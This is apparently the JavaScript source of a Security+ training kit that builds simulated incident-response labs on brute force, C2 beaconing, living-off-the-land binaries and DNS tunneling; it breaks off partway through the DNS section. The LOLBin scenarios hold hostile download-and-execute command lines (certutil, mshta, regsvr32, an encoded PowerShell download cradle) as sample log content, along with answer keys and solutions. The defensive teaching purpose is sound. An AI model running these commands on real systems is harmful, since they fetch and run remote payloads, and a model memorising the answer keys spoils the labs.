/* ==========================================================================
   Domain 4.0 Security Operations — lab families
   A. Authentication attacks in logs: brute force & password spraying (10)
   B. C2 beacon hunting on servers (10)
   C. Living-off-the-land binaries on Windows endpoints (10)
   D. DNS tunneling / exfiltration (10)
   E. Lateral movement & credential attacks in Windows event logs (10)
   F. Vulnerability scan triage & prioritization (10)
   ========================================================================== */
(function () {
  const K = window.SECPLUS_KIT;

  /* ----------------------------------------------------------------------
     A. BRUTE FORCE & PASSWORD SPRAYING
     ---------------------------------------------------------------------- */
  const AUTH = [
    { org: 'Northwind Health', host: 'sftp01', svc: 'ssh', mode: 'brute', ip: '203.0.113.91', user: 'svc_lab', fails: 14, noise: ['10.40.5.20'] },
    { org: 'Contoso Logistics', host: 'portal01', svc: 'web', mode: 'brute', ip: '198.51.100.77', user: 'dispatch', fails: 18, noise: ['10.22.1.15'] },
    { org: 'Fabrikam Bank', host: 'TS-BRANCH03', svc: 'rdp', mode: 'brute', ip: '185.191.171.13', user: 'branchadmin', fails: 11, noise: ['10.50.3.12'] },
    { org: 'Tailspin Toys', host: 'git01', svc: 'ssh', mode: 'spray', ip: '45.148.10.200', user: 'kmorgan', users: ['akim', 'bpatel', 'cjones', 'dlopez', 'kmorgan', 'lwhite', 'mnguyen', 'opark', 'rsingh'], pw: 'Winter2026!', noise: ['10.8.3.40'] },
    { org: 'Adatum Energy', host: 'owa', svc: 'web', mode: 'spray', ip: '91.240.118.5', user: 'j.fischer', users: ['a.berg', 'c.vogel', 'e.wolf', 'h.klein', 'j.fischer', 'm.koch', 'p.braun', 's.lang'], pw: 'Adatum2026', noise: ['10.60.4.21'] },
    { org: 'Litware Labs', host: 'jump02', svc: 'ssh', mode: 'brute', ip: '193.32.162.77', user: 'builder', fails: 22, noise: ['10.70.1.9', '10.70.1.10'] },
    { org: 'Proseware Insurance', host: 'RDS-CLAIMS', svc: 'rdp', mode: 'spray', ip: '80.94.95.15', user: 'tpowell', users: ['agreen', 'bking', 'cyoung', 'dhall', 'tpowell', 'wscott', 'yreed'], pw: 'Welcome1!', noise: ['192.168.50.30'] },
    { org: 'Woodgrove Retail', host: 'vpn-portal', svc: 'web', mode: 'brute', ip: '141.98.11.90', user: 'storemgr12', fails: 27, noise: ['10.31.12.5'] },
    { org: 'Wide World Importers', host: 'edi-sftp', svc: 'ssh', mode: 'spray', ip: '64.62.197.30', user: 'edi_partner7', users: ['edi_partner1', 'edi_partner2', 'edi_partner3', 'edi_partner4', 'edi_partner5', 'edi_partner6', 'edi_partner7', 'edi_partner8'], pw: 'Partner123', noise: ['10.90.2.40'] },
    { org: 'Trey Research', host: 'TS-LAB', svc: 'rdp', mode: 'brute', ip: '5.181.80.120', user: 'labadmin', fails: 16, noise: ['10.55.1.33'] },
  ];
  function authLine(svc, t, ok, user, ip, host, pid) {
    const ts = 'Dec  1 ' + K.hms(t);
    if (svc === 'ssh') return ts + ' ' + host + ' sshd[' + pid + ']: ' + (ok ? 'Accepted password for ' + user : 'Failed password for ' + user) + ' from ' + ip + ' port ' + (40000 + (pid % 9000)) + ' ssh2';
    if (svc === 'web') return '2026-12-01T' + K.hms(t) + 'Z ' + host + ' auth: ' + (ok ? 'LOGIN_SUCCESS' : 'LOGIN_FAILURE') + ' user=' + user + ' src=' + ip + ' ua="Mozilla/5.0"';
    return '2026-12-01 ' + K.hms(t) + ' EventID=' + (ok ? '4624' : '4625') + ' LogonType=10 TargetUserName=' + user + ' IpAddress=' + ip + ' Workstation=' + host + (ok ? '' : ' Status=0xC000006A');
  }
  AUTH.forEach((v, i) => {
    const r = K.rng(500 + i);
    const ev = [];
    let pid = 3100 + i * 50;
    let t = 2 * 3600 + 14 * 60 + i * 37;
    v.noise.forEach((n, k) => {
      ev.push([1 * 3600 + k * 600, authLine(v.svc, 1 * 3600 + k * 600, true, ['opsadmin', 'svc_backup', 'helpdesk'][k % 3], n, v.host, pid++)]);
      ev.push([2 * 3600 + 30 * 60 + k * 90, authLine(v.svc, 2 * 3600 + 30 * 60 + k * 90, false, 'helpdesk', n, v.host, pid++)]);
    });
    let attackFails = 0;
    if (v.mode === 'brute') {
      for (let k = 0; k < v.fails; k++) { ev.push([t, authLine(v.svc, t, false, k < 4 ? ['admin', 'root', 'test', 'oracle'][k] : v.user, v.ip, v.host, pid++)]); t += 2 + Math.floor(r() * 2); attackFails++; }
    } else {
      v.users.forEach((u) => { if (u !== v.user) { ev.push([t, authLine(v.svc, t, false, u, v.ip, v.host, pid++)]); t += 20 + Math.floor(r() * 10); attackFails++; } });
    }
    ev.push([t + 3, authLine(v.svc, t + 3, true, v.user, v.ip, v.host, pid++)]);
    ev.sort((a, b) => a[0] - b[0]);
    const file = v.svc === 'ssh' ? 'auth.log' : v.svc === 'web' ? 'portal_auth.log' : 'security_4625.txt';
    const files = { [file]: ev.map((e) => e[1]).join('\n') };
    const failKey = v.svc === 'ssh' ? 'Failed password' : v.svc === 'web' ? 'LOGIN_FAILURE' : '4625';
    const okKey = v.svc === 'ssh' ? 'Accepted' : v.svc === 'web' ? 'LOGIN_SUCCESS' : '4624';
    const win = v.svc === 'rdp';
    const blockRe = win
      ? new RegExp('^netsh\\s+advfirewall\\s+firewall\\s+add\\s+rule\\b(?=.*dir=in)(?=.*action=block)(?=.*remoteip=' + K.esc(v.ip) + ')', 'i')
      : new RegExp('^iptables\\s+(?=.*-[AI]\\s+INPUT)(?=.*-s\\s+' + K.esc(v.ip) + '(\\/32)?\\b)(?=.*-j\\s+(DROP|REJECT))');
    const blockSol = win ? 'netsh advfirewall firewall add rule name="Block ' + v.ip + '" dir=in action=block remoteip=' + v.ip : 'iptables -I INPUT -s ' + v.ip + ' -j DROP';
    const grepCmd = win ? 'findstr "' + failKey + '" ' + file : 'grep "' + failKey + '" ' + file;
    const objectives = [
      { id: 'o1', text: 'Filter ' + file + ' for failed authentications.', check: { cmd: new RegExp('^(grep|egrep|findstr|awk|cat|type)\\b.*(' + K.esc(failKey) + '|' + K.esc(file) + ')', 'i') } },
      { id: 'o2', text: 'Submit the source IP of the attack.', check: { submit: K.exact(v.ip) } },
      { id: 'o3', text: 'Check for a successful login from that IP and submit the compromised account.', check: { submit: K.exact(v.user) } },
    ];
    const solution = [grepCmd, 'submit ' + v.ip, (win ? 'findstr ' : 'grep ') + okKey + ' ' + file, 'submit ' + v.user];
    if (v.mode === 'spray') {
      objectives.push({ id: 'o4', text: 'Each account was tried only once. Submit the name of this attack technique.', check: { submit: /^(password[- ]?)?spray(ing)?( attack)?$/i } });
      solution.push('submit password spraying');
    } else {
      objectives.push({ id: 'o4', text: 'Submit the exact number of failed attempts from the attacker IP.', check: { submit: new RegExp('^' + attackFails + '$') } });
      solution.push((win ? 'findstr ' + failKey + ' ' + file + ' | findstr ' + v.ip + ' | ' : 'grep "' + failKey + '" ' + file + ' | grep -c ') + (win ? 'wc -l' : v.ip), 'submit ' + attackFails);
    }
    objectives.push({ id: 'o5', text: 'Contain: block the source at the host firewall (' + (win ? 'netsh advfirewall' : 'iptables') + ').', check: { cmd: blockRe } });
    solution.push(blockSol);
    const good = v.mode === 'spray'
      ? 'Enforce MFA, block common/breached passwords with a banned-password list, use smart lockout, and reset the compromised account'
      : 'Enforce MFA / key-based auth, apply account lockout or rate limiting, and reset the compromised account';
    const rem = K.choice('r1', 'Which long-term control set BEST addresses this ' + (v.mode === 'spray' ? 'password spray' : 'brute-force') + ' compromise?', good, ['Rename the login page or change the service port', 'Raise the SIEM threshold so the alert fires less often', 'Permanently block the attacker\'s whole /8 network'], v.mode === 'spray' ? 'Spraying stays under per-account lockout by trying one common password across many accounts. MFA and banned-password lists defeat it; per-IP blocks are easily evaded with new IPs.' : 'Brute force hammers one account. Lockout/rate limiting and MFA stop it; obscurity and blanket geo-blocks do not fix the root cause.', i % 4);
    objectives.push({ id: 'or', text: 'Choose the long-term control in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: (v.mode === 'spray' ? 'Password Spray' : 'Brute Force') + ' against ' + v.host + ' (' + v.svc.toUpperCase() + ')',
      domain: 4, difficulty: K.diff(i), estMinutes: 12 + (i % 3) * 3,
      tags: [win ? 'findstr' : 'grep', 'authentication logs', v.mode === 'spray' ? 'password spraying' : 'brute force', win ? 'netsh' : 'iptables'],
      scenario: v.org + ': the SIEM fired "Excessive authentication failures" for ' + v.host + '. The relevant log has been staged as ' + file + '. Identify the source, determine whether any login succeeded, characterise the attack, and contain it at the host firewall while the perimeter change is approved.',
      topology: '  Internet ──> edge-fw ──' + (v.svc === 'ssh' ? 'tcp/22' : v.svc === 'web' ? 'tcp/443' : 'tcp/3389') + '──> ' + v.host + '\n  Legit admin sources: ' + v.noise.join(', '),
      prompt: win ? 'C:\\IR\\' + v.host + '>' : 'root@' + v.host + ':/var/log#',
      iptables: win ? undefined : { INPUT: 'ACCEPT', OUTPUT: 'ACCEPT', FORWARD: 'DROP' },
      files,
      commands: [
        { match: blockRe, output: win ? 'Ok.' : '' },
        { match: /^(ls|dir)(\s+.*)?$/, output: K.lsOut(files) },
      ],
      objectives,
      remediation: [rem],
      hints: [grepCmd + '   (then look at which IP repeats)', 'Search for successes: ' + (win ? 'findstr ' : 'grep ') + okKey + ' ' + file, 'Answers: ' + v.ip + ', ' + v.user + ', ' + (v.mode === 'spray' ? 'password spraying' : attackFails) + '. Block: ' + blockSol],
      solution,
      debrief: (v.mode === 'spray' ? 'Password spraying' : 'Brute force') + ' led to a valid login as ' + v.user + '. Exam tie-ins: authentication indicators, account lockout vs spraying, MFA, containment, and log analysis with grep/findstr.',
    });
  });

  /* ----------------------------------------------------------------------
     B. C2 BEACON HUNTING
     ---------------------------------------------------------------------- */
  const C2 = [
    { org: 'Northwind Health', host: 'pacs-02', ip: '10.40.10.11', proc: 'dbus-daemon-x', path: '/var/tmp/.cache/dbus-daemon-x', user: 'pacs', pid: 4471, c2: '45.61.137.12', port: 443, iv: 30 },
    { org: 'Contoso Logistics', host: 'wms-01', ip: '10.22.15.10', proc: 'kthreadd2', path: '/dev/shm/kthreadd2', user: 'wms', pid: 2290, c2: '194.165.16.71', port: 8443, iv: 120 },
    { org: 'Fabrikam Bank', host: 'swift-gw', ip: '172.16.60.4', proc: 'systemd-resolve', path: '/tmp/.ICE-unix/systemd-resolve', user: 'nobody', pid: 6612, c2: '91.193.75.40', port: 53, iv: 45 },
    { org: 'Tailspin Toys', host: 'shop-web02', ip: '10.8.20.12', proc: 'php-fpm7', path: '/var/www/shop/uploads/.php-fpm7', user: 'www-data', pid: 3318, c2: '185.225.74.91', port: 4444, iv: 60 },
    { org: 'Adatum Energy', host: 'hist-01', ip: '10.60.1.10', proc: 'crond-update', path: '/usr/local/lib/.crond-update', user: 'root', pid: 1902, c2: '109.70.100.33', port: 80, iv: 300 },
    { org: 'Litware Labs', host: 'build-02', ip: '10.70.20.21', proc: 'node-agent', path: '/home/builder/.npm/_cacache/node-agent', user: 'builder', pid: 7730, c2: '146.70.53.2', port: 9001, iv: 15 },
    { org: 'Proseware Insurance', host: 'claims-app', ip: '192.168.50.44', proc: 'java-update', path: '/opt/claims/tmp/java-update', user: 'claims', pid: 5120, c2: '5.252.178.9', port: 443, iv: 90 },
    { org: 'Woodgrove Retail', host: 'pos-db', ip: '10.31.4.5', proc: 'mysqld_helper', path: '/var/lib/mysql/.mysqld_helper', user: 'mysql', pid: 2851, c2: '23.106.223.19', port: 8080, iv: 60, jitter: true },
    { org: 'Wide World Importers', host: 'edi-gw', ip: '10.90.2.20', proc: 'sshd-keygen', path: '/run/user/1001/sshd-keygen', user: 'edi', pid: 4096, c2: '45.155.205.233', port: 22, iv: 180, jitter: true },
    { org: 'Trey Research', host: 'lims-app', ip: '10.55.7.10', proc: 'python3.11-ext', path: '/srv/lims/venv/bin/python3.11-ext', user: 'lims', pid: 8812, c2: '185.141.62.123', port: 443, iv: 240, jitter: true },
  ];
  C2.forEach((v, i) => {
    const r = K.rng(700 + i);
    const lport = 40000 + i * 371;
    const netstat = 'Active Internet connections (servers and established)\nProto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name\ntcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      801/sshd\ntcp        0      0 ' + (v.ip + ':22').padEnd(23) + ' 10.0.99.14:60211        ESTABLISHED 3307/sshd: root@pts\ntcp        0     64 ' + (v.ip + ':' + lport).padEnd(23) + ' ' + (v.c2 + ':' + v.port).padEnd(23) + ' ESTABLISHED ' + v.pid + '/' + v.proc + '\ntcp        0      0 ' + (v.ip + ':' + (lport + 7)).padEnd(23) + ' 10.0.2.53:53            TIME_WAIT   -';
    const ps = 'USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\nroot         1  0.0  0.1 167700 11764 ?        Ss   Nov28   0:09 /sbin/init\nroot       801  0.0  0.0  15432  9012 ?        Ss   Nov28   0:00 sshd: /usr/sbin/sshd -D\n' + v.user.padEnd(8) + ' ' + String(v.pid).padStart(5) + '  0.3  0.1  98112  8120 ?        S    09:12   0:41 ' + v.path + '\nroot      3307  0.0  0.0  17120 10892 ?        Ss   13:58   0:00 sshd: root@pts/0';
    let t = 14 * 3600;
    const pkts = [];
    const deltas = [];
    for (let k = 0; k < 6; k++) {
      const frac = Math.floor(r() * 900000);
      pkts.push(K.hms(t) + '.' + String(frac).padStart(6, '0') + ' IP ' + v.ip + '.' + lport + ' > ' + v.c2 + '.' + v.port + ': Flags [P.], length ' + (48 + (k === 3 ? 4096 : 0)));
      pkts.push(K.hms(t) + '.' + String(frac + 80000).padStart(6, '0') + ' IP ' + v.c2 + '.' + v.port + ' > ' + v.ip + '.' + lport + ': Flags [P.], length 16');
      const d = v.jitter ? Math.round(v.iv * (0.9 + r() * 0.2)) : v.iv;
      deltas.push(d);
      t += d;
    }
    const files = { 'netflow_alert.txt': 'src=' + v.ip + ' dst=' + v.c2 + ' dport=' + v.port + ' duration=04:12:55 pattern=periodic', 'ir-playbook.txt': '1 Identify 2 Scope 3 Preserve volatile evidence 4 Contain (network) 5 Eradicate 6 Recover 7 Lessons learned' };
    const ivRe = v.jitter ? new RegExp('^(' + (v.iv - Math.round(v.iv * 0.1)) + '|' + Array.from({ length: Math.round(v.iv * 0.2) + 1 }, (_, k) => v.iv - Math.round(v.iv * 0.1) + k).join('|') + ')\\s*(s|sec|secs|seconds)?$', 'i') : new RegExp('^' + v.iv + '\\s*(s|sec|secs|seconds)?$', 'i');
    const objectives = [
      { id: 'o1', text: 'List active connections with owning processes.', check: { cmd: /^(netstat\s+-[a-z]*p|ss\s+-[a-z]*p)/ } },
      { id: 'o2', text: 'Submit the C2 server IP address.', check: { submit: new RegExp('^' + K.esc(v.c2) + '(:' + v.port + ')?$') } },
      { id: 'o3', text: 'Submit the full on-disk path of the implant.', check: { submit: K.exact(v.path) } },
      { id: 'o4', text: 'Read beacon.pcap with tcpdump and submit the beacon interval in seconds' + (v.jitter ? ' (the average; it has jitter).' : '.'), check: { submit: ivRe } },
      { id: 'o5', text: 'Contain egress to the C2 with an OUTPUT DROP rule (do not kill the process yet).', check: { cmd: new RegExp('^iptables\\s+(?=.*-[AI]\\s+OUTPUT)(?=.*-d\\s+' + K.esc(v.c2) + '(\\/\\d+)?\\b)(?=.*-j\\s+(DROP|REJECT))') } },
    ];
    const solution = ['netstat -antp', 'submit ' + v.c2, 'ps aux | grep ' + v.pid, 'submit ' + v.path, 'tcpdump -nn -r beacon.pcap', 'submit ' + v.iv, 'iptables -A OUTPUT -d ' + v.c2 + ' -j DROP'];
    if (i >= 3) {
      objectives.push({ id: 'o6', text: 'Hash the implant with sha256sum for the IOC report.', check: { cmd: new RegExp('^sha256sum\\s+' + K.esc(v.path) + '$') } });
      solution.push('sha256sum ' + v.path);
    }
    const rem = K.choice('r1', 'Egress is blocked. What comes next according to the playbook?', 'Capture memory and /proc evidence, image the disk and hash everything, then eradicate (kill, remove persistence, rebuild) and recover', ['Reboot immediately to clear the infection', 'Delete the implant file and close the ticket', 'Unblock the C2 so the attacker does not notice'], 'Order of volatility: memory first (the implant may only exist fully in RAM), then disk, with chain of custody. Eradication follows evidence preservation; rebooting or deleting destroys artifacts needed for scoping.', (i + 3) % 4);
    objectives.push({ id: 'or', text: 'Choose the next IR step in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'Beacon Hunt: ' + v.proc + ' on ' + v.host,
      domain: 4, difficulty: K.diff(i), estMinutes: 14 + (i % 3) * 4,
      tags: ['netstat', 'ps', 'tcpdump', 'iptables', 'C2'],
      scenario: v.org + ': NetFlow analytics flagged ' + v.host + ' (' + v.ip + ') for a long-lived, periodic outbound session to ' + v.c2 + ' on port ' + v.port + '. No EDR is deployed on this server. You have a root shell and a 10-minute capture (beacon.pcap). Attribute the connection to a process, characterise the beaconing and contain egress without destroying volatile evidence.',
      topology: '  ' + v.host + ' (' + v.ip + ') ──> core ──> egress-fw ──> Internet (' + v.c2 + ':' + v.port + ')',
      prompt: 'root@' + v.host + ':~#',
      iptables: { INPUT: 'ACCEPT', OUTPUT: 'ACCEPT', FORWARD: 'DROP' },
      files,
      commands: [
        { match: /^(netstat\s+-[a-z]*|ss\s+-[a-z]*)/, output: netstat },
        { match: /^ps\s+(aux|-ef|-aux|axu)/, output: ps },
        { match: /^tcpdump\s+(?=.*-r\s+beacon\.pcap)/, output: 'reading from file beacon.pcap, link-type EN10MB (Ethernet)\n' + pkts.join('\n') },
        { match: /^tcpdump\b/, output: 'Live capture disabled. Use: tcpdump -nn -r beacon.pcap' },
        { match: new RegExp('^sha256sum\\s+' + K.esc(v.path) + '$'), output: K.hex(K.rng(900 + i), 64) + '  ' + v.path },
        { match: new RegExp('^(ls\\s+-\\S+\\s+)?\\/proc\\/' + v.pid + '\\/exe$'), output: 'lrwxrwxrwx 1 ' + v.user + ' ' + v.user + ' 0 Dec  2 09:12 /proc/' + v.pid + '/exe -> ' + v.path },
        { match: new RegExp('^kill\\b.*' + v.pid), output: 'kill: blocked by IR playbook: preserve volatile evidence and contain at the network first.' },
        { match: /^ls(\s+-\S+)*\s*$/, output: 'beacon.pcap  ' + K.lsOut(files) },
      ],
      objectives,
      remediation: [rem],
      hints: ['netstat -antp shows the PID/program talking to ' + v.c2 + '.', 'ps aux | grep ' + v.pid + ' gives the path. In the pcap, subtract consecutive outbound timestamps.', 'Interval ≈ ' + v.iv + ' s. Contain: iptables -A OUTPUT -d ' + v.c2 + ' -j DROP'],
      solution,
      debrief: 'Fixed-interval' + (v.jitter ? ' (jittered)' : '') + ' outbound sessions are a hallmark of C2 beaconing. Exam tie-ins: IoCs, network vs host indicators, order of volatility, containment before eradication.',
    });
  });

  /* ----------------------------------------------------------------------
     C. LIVING OFF THE LAND (Windows)
     ---------------------------------------------------------------------- */
  const LOL = [
    { org: 'Northwind Health', host: 'NW-RN-042', user: 'k.alvarez', bin: 'bitsadmin', parent: 'EXCEL.EXE', cmd: 'bitsadmin /transfer job1 /download /priority high http://45.142.212.61/u.png C:\\Users\\Public\\upd.exe', drop: 'C:\\Users\\Public\\upd.exe', fam: 'Formbook', persist: ['Run key', 'HKCU\\...\\Run\\UpdSvc', 'UpdSvc'] },
    { org: 'Contoso Logistics', host: 'CL-DISP-07', user: 'r.osei', bin: 'mshta', parent: 'OUTLOOK.EXE', cmd: 'mshta http://91.215.85.40/inv.hta', drop: 'C:\\Users\\r.osei\\AppData\\Local\\Temp\\inv.exe', fam: 'Lumma Stealer', persist: ['Scheduled task', 'TaskName=\\ContosoSync', 'ContosoSync'] },
    { org: 'Fabrikam Bank', host: 'FB-TELLER-11', user: 'm.ito', bin: 'regsvr32', parent: 'WINWORD.EXE', cmd: 'regsvr32 /s /n /u /i:http://103.75.190.11/x.sct scrobj.dll', drop: 'C:\\ProgramData\\x64\\svc.dll', fam: 'Cobalt Strike', persist: ['Service', 'ServiceName=FbUpdateSvc', 'FbUpdateSvc'] },
    { org: 'Tailspin Toys', host: 'TT-MKT-03', user: 'l.berg', bin: 'rundll32', parent: 'explorer.exe', cmd: 'rundll32.exe C:\\Users\\l.berg\\Downloads\\invoice.dll,DllRegisterServer', drop: 'C:\\Users\\l.berg\\Downloads\\invoice.dll', fam: 'QakBot', persist: ['Run key', 'HKCU\\...\\Run\\Mktg', 'Mktg'] },
    { org: 'Adatum Energy', host: 'AE-ENG-21', user: 'p.schmidt', bin: 'powershell', parent: 'WINWORD.EXE', cmd: 'powershell -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAOAA1AC4AMQAwADAALgA4ADcALgAyADAAMgAvAGEAJwApAA==', drop: 'C:\\Users\\p.schmidt\\AppData\\Roaming\\a.ps1', fam: 'AsyncRAT', persist: ['WMI subscription', 'EventConsumer=AdatumUpd', 'AdatumUpd'], decoded: "IEX(New-Object Net.WebClient).DownloadString('http://185.100.87.202/a')" },
    { org: 'Litware Labs', host: 'LW-DEV-88', user: 'j.wu', bin: 'msiexec', parent: 'chrome.exe', cmd: 'msiexec /q /i http://45.9.74.12/teams_update.msi', drop: 'C:\\Windows\\Installer\\8f1a2.msi', fam: 'DarkGate', persist: ['Startup folder', 'Startup\\teams.lnk', 'teams.lnk'] },
    { org: 'Proseware Insurance', host: 'PI-ADJ-15', user: 'c.dunn', bin: 'wmic', parent: 'cmd.exe', cmd: 'wmic process call create "C:\\Users\\Public\\p.exe"', drop: 'C:\\Users\\Public\\p.exe', fam: 'Remcos', persist: ['Run key', 'HKCU\\...\\Run\\Remcos', 'Remcos'] },
    { org: 'Woodgrove Retail', host: 'WG-MGR-02', user: 'a.ross', bin: 'certutil', parent: 'WINWORD.EXE', cmd: 'certutil -urlcache -split -f http://62.204.41.88/a.txt C:\\Users\\Public\\a.exe', drop: 'C:\\Users\\Public\\a.exe', fam: 'RedLine', persist: ['Scheduled task', 'TaskName=\\WGHelper', 'WGHelper'] },
    { org: 'Wide World Importers', host: 'WWI-FIN-04', user: 's.khan', bin: 'installutil', parent: 'powershell.exe', cmd: 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false /U C:\\Users\\Public\\inst.dll', drop: 'C:\\Users\\Public\\inst.dll', fam: 'njRAT', persist: ['Service', 'ServiceName=WwiPrint', 'WwiPrint'] },
    { org: 'Trey Research', host: 'TR-SCI-33', user: 'h.park', bin: 'schtasks', parent: 'cmd.exe', cmd: 'schtasks /create /sc minute /mo 30 /tn "TreySync" /tr "C:\\Users\\Public\\ts.exe" /f', drop: 'C:\\Users\\Public\\ts.exe', fam: 'Agent Tesla', persist: ['Scheduled task', 'TaskName=\\TreySync', 'TreySync'] },
  ];
  LOL.forEach((v, i) => {
    const hash = K.hex(K.rng(1100 + i), 64);
    const fams = ['Emotet', 'IcedID', 'Ursnif'].map((f, k) => K.hex(K.rng(1200 + i * 3 + k), 64) + ',' + f).concat([hash + ',' + v.fam]).sort();
    const grandparent = { 'EXCEL.EXE': 'OUTLOOK.EXE', 'WINWORD.EXE': 'OUTLOOK.EXE', 'OUTLOOK.EXE': 'explorer.exe', 'explorer.exe': 'userinit.exe', 'chrome.exe': 'explorer.exe', 'cmd.exe': 'WINWORD.EXE', 'powershell.exe': 'EXCEL.EXE' }[v.parent];
    const binImg = v.bin === 'installutil' ? 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe' : 'C:\\Windows\\System32\\' + (v.bin === 'powershell' ? 'WindowsPowerShell\\v1.0\\powershell' : v.bin) + '.exe';
    const lines = [
      '2026-12-01 08:40:11 EventID=1 Image=C:\\Windows\\explorer.exe User=CORP\\' + v.user,
      '2026-12-01 08:44:50 EventID=1 Image=...\\' + v.parent + ' ParentImage=...\\' + grandparent + ' User=CORP\\' + v.user,
      '2026-12-01 08:45:03 EventID=1 Image=' + binImg + ' CommandLine=' + v.cmd + ' ParentImage=...\\' + v.parent + ' User=CORP\\' + v.user,
      '2026-12-01 08:45:04 EventID=3 Image=' + binImg + ' DestinationPort=' + (v.bin === 'rundll32' ? '443' : '80') + ' Protocol=tcp',
      '2026-12-01 08:45:06 EventID=11 TargetFilename=' + v.drop,
      v.decoded ? '2026-12-01 08:45:05 EventID=4104 ScriptBlockText=' + v.decoded : null,
      '2026-12-01 08:45:20 EventID=' + (v.persist[0] === 'Run key' ? '13 TargetObject=' + v.persist[1] : v.persist[0] === 'Scheduled task' ? '4698 ' + v.persist[1] : v.persist[0] === 'Service' ? '7045 ' + v.persist[1] : v.persist[0] === 'WMI subscription' ? '20 ' + v.persist[1] : '11 TargetFilename=C:\\Users\\' + v.user + '\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\' + v.persist[1]) + ' Details=' + v.drop,
      '2026-12-01 09:02:33 EventID=1 Image=C:\\Windows\\System32\\svchost.exe ParentImage=C:\\Windows\\System32\\services.exe User=NT AUTHORITY\\SYSTEM',
    ].filter(Boolean);
    const files = { 'sysmon_events.txt': lines.join('\n'), 'ioc_feed.txt': '# sha256,family\n' + fams.join('\n') };
    const dropEsc = K.esc(v.drop);
    const hashRe = new RegExp('^(certutil(\\.exe)?\\s+-hashfile\\s+"?' + dropEsc + '"?(\\s+SHA256)?|Get-FileHash\\s+(-Path\\s+)?"?' + dropEsc + '"?(\\s+-Algorithm\\s+SHA256)?)\\s*$', 'i');
    const objectives = [
      { id: 'o1', text: 'Search sysmon_events.txt for ' + v.bin + ' activity.', check: { cmd: new RegExp('^(findstr|grep|select-string|type\\s+.*\\|\\s*findstr|cat\\s+.*\\|\\s*grep)\\b.*' + v.bin, 'i') } },
      { id: 'o2', text: 'Submit the parent process that launched ' + v.bin + '.', check: { submit: K.exact(v.parent, [v.parent.replace(/\.exe$/i, '')]) } },
      { id: 'o3', text: 'Hash the dropped file with SHA256 (certutil -hashfile or Get-FileHash).', check: { cmd: hashRe } },
      { id: 'o4', text: 'Match the hash in ioc_feed.txt and submit the malware family.', check: { submit: new RegExp('^' + v.fam.replace(/\s+/g, '\\s?') + '$', 'i') } },
      { id: 'o5', text: 'Submit the name of the persistence entry (' + v.persist[0] + ').', check: { submit: K.exact(v.persist[2]) } },
    ];
    const solution = ['findstr /i ' + v.bin + ' sysmon_events.txt', 'submit ' + v.parent, 'certutil -hashfile ' + v.drop + ' SHA256', 'findstr ' + hash.slice(0, 12) + ' ioc_feed.txt', 'submit ' + v.fam, 'submit ' + v.persist[2]];
    if (v.decoded) {
      objectives.push({ id: 'o6', text: 'Find the decoded ScriptBlock (EventID 4104) and submit the download host IP.', check: { submit: /^185\.100\.87\.202$/ } });
      solution.push('findstr 4104 sysmon_events.txt', 'submit 185.100.87.202');
    }
    const rem = K.choice('r1', 'Best immediate response for ' + v.host + '?', 'Isolate the endpoint via EDR, reset ' + v.user + ' credentials from a clean device, block the hash/C2 enterprise-wide and remove the ' + v.persist[0].toLowerCase(), ['Uninstall ' + v.bin + ' from every Windows machine', 'Delete the dropped file and close the ticket', 'Email the user asking them to be more careful'], 'LOLBins are signed OS components, so you cannot simply remove them; constrain them with application control and ASR rules. Isolation stops further damage while preserving evidence; persistence and stolen credentials must also be addressed.', i % 4);
    objectives.push({ id: 'or', text: 'Choose the immediate response in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'LOLBin Alert: ' + v.bin + ' on ' + v.host,
      domain: 4, difficulty: K.diff(i), estMinutes: 12 + (i % 3) * 3,
      tags: [v.bin, 'Sysmon', 'living off the land', 'findstr', 'IoC'],
      scenario: v.org + ': a detection rule fired on ' + v.host + ' because the signed Windows binary ' + v.bin + ' was used in an unusual way. Review the Sysmon export, establish process lineage, hash the dropped file, match it to threat intel and identify persistence.',
      topology: '  ' + v.host + ' (user: ' + v.user + ') ──> proxy ──> Internet\n  Telemetry: Sysmon → SIEM; exported to C:\\IR\\' + v.host,
      prompt: 'C:\\IR\\' + v.host + '>',
      files,
      commands: [
        { match: hashRe, output: 'SHA256 hash of ' + v.drop + ':\n' + hash + '\nCertUtil: -hashfile command completed successfully.' },
        { match: /^(dir|ls)(\s+.*)?$/i, output: K.lsOut(files) },
      ],
      objectives,
      remediation: [rem],
      hints: ['findstr /i ' + v.bin + ' sysmon_events.txt — then read ParentImage.', 'certutil -hashfile ' + v.drop + ' SHA256, then findstr <first chars of hash> ioc_feed.txt', 'Answers: ' + v.parent + ', ' + v.fam + ', ' + v.persist[2] + '.'],
      solution,
      debrief: v.parent + ' → ' + v.bin + ' → ' + v.drop + ' → ' + v.persist[0] + '. Exam tie-ins: living-off-the-land techniques, process lineage, hashing for IoC matching, persistence mechanisms, EDR isolation and application control.',
    });
  });

  /* ----------------------------------------------------------------------
     D. DNS TUNNELING
     ---------------------------------------------------------------------- */
  const DNS = [
    { org: 'Northwind Health', src: '10.40.11.23', dom: 'cdn-telemetry.net', type: 'TXT', n: 9 },
    { org: 'Contoso Logistics', src: '10.22.7.41', dom: 'updates-ms.org', type: 'A', n: 11 },
    { org: 'Fabrikam Bank', src: '172.16.40.88', dom: 'fbk-analytics.com', type: 'TXT', n: 8 },
    { org: 'Tailspin Toys', src: '10.8.5.19', dom: 'img-cache.io', type: 'CNAME', n: 10 },
    { org: 'Adatum Energy', src: '10.60.3.7', dom: 'grid-status.info', type: 'TXT', n: 12 },
    { org: 'Litware Labs', src: '10.70.20.45', dom: 'pkg-mirror.dev', type: 'NULL', n: 9 },
    { org: 'Proseware Insurance', src: '192.168.50.71', dom: 'claimscheck.net', type: 'MX', n: 7 },
